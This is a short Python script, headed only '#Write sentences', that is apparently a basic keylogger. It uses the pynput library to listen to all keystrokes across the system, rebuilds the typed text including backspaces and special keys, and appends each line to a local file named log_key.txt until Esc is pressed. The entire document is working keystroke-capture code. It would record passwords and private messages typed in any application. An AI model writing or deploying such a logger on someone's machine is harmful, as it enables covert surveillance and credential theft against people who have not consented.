#Write sentences 

from pynput import keyboard 

sentence_buffer = ""
def log_key(key):
    global sentence_buffer
    try : 
        sentence_buffer+=key.char
    except AttributeError:
        if key ==keyboard.Key.space :
            sentence_buffer +=" "
        elif key==keyboard.Key.enter :
            save_and_clear_buffer()
        elif key ==keyboard.Key.esc : 
            save_and_clear_buffer()
            return False
        elif key == keyboard.Key.backspace :
            sentence_buffer = sentence_buffer[:-1] 
        else : 
            sentence_buffer += f"[{key.name}]"

def save_and_clear_buffer():
    global sentence_buffer 
    if sentence_buffer.strip() :
        with open("log_key.txt","a") as file :
            file.write(sentence_buffer+"\n")
        sentence_buffer =""
with keyboard.Listener(on_press=log_key) as listener : 
    listener.join()